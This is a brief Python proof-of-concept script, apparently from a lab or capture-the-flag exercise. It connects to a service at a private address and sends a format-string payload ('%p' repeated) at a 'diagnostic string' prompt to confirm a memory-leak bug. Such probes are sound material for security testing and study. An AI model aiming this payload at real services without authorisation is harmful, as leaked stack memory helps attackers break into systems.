#!/usr/bin/env python3
"""Small probe used to confirm the diagnostic format-string bug."""

import socket
import sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "172.31.102.101"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 10134


def recv_until(sock, marker=b"Enter diagnostic string:", timeout=2):
    sock.settimeout(timeout)
    data = b""
    while marker not in data:
        try:
            chunk = sock.recv(4096)
        except socket.timeout:
            break
        if not chunk:
            break
        data += chunk
    return data


with socket.create_connection((HOST, PORT), timeout=5) as s:
    print(recv_until(s).decode(errors="replace"), end="")
    s.sendall(b"%p.%p.%p.%p.%p.%p.%p.%p\n")
    print(recv_until(s, b"Enter model name:").decode(errors="replace"), end="")
